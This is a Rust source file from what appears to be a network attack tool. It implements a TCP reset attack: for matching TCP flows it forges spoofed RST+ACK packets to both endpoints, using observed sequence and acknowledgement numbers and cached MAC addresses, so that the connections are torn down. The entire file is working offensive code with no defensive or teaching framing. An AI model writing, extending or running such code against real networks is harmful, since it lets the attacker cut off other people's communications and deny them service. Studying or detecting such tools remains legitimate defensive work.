//! Kill TCP connections by injecting RSTs from both endpoints.

use std::net::Ipv4Addr;

use crate::attack::MacCache;
use crate::net::raw::Injector;
use crate::types::DecodedPacket;

const RST_ACK: u8 = 0x14;

pub struct RstKiller {
    pub port: Option<u16>,
    macs: MacCache,
}

impl RstKiller {
    pub fn new(port: Option<u16>) -> Self {
        Self { port, macs: MacCache::new() }
    }

    pub fn on_packet(&mut self, p: &DecodedPacket, injector: &Injector) -> bool {
        let flow = match &p.flow_key {
            Some(f) => f.clone(),
            None => return false,
        };
        if flow.protocol != 6 {
            return false;
        }
        if let Some(want) = self.port {
            if flow.dst_port != want && flow.src_port != want {
                return false;
            }
        }

        let seq = match p.get_field("tcp.seq").and_then(|s| s.parse::<u32>().ok()) {
            Some(s) => s,
            None => return false,
        };
        let ack = match p.get_field("tcp.ack").and_then(|s| s.parse::<u32>().ok()) {
            Some(a) => a,
            None => return false,
        };

        let (src_ip, dst_ip) = match (as_v4(flow.src_ip), as_v4(flow.dst_ip)) {
            (Some(a), Some(b)) => (a, b),
            _ => return false,
        };

        let to_dst = match self.macs.get(dst_ip) {
            Some(m) => m,
            None => return false,
        };
        let to_src = match self.macs.get(src_ip) {
            Some(m) => m,
            None => return false,
        };

        // Client -> server: next byte the server expects.
        let _ = injector.send_tcp(
            to_dst, src_ip, dst_ip, flow.src_port, flow.dst_port,
            ack, 0, RST_ACK, &[],
        );
        // Server -> client: next byte the client expects.
        let next = seq.wrapping_add(p.raw_length as u32);
        let _ = injector.send_tcp(
            to_src, dst_ip, src_ip, flow.dst_port, flow.src_port,
            next, 0, RST_ACK, &[],
        );

        true
    }
}

fn as_v4(ip: std::net::IpAddr) -> Option<Ipv4Addr> {
    match ip {
        std::net::IpAddr::V4(v) => Some(v),
        _ => None,
    }
}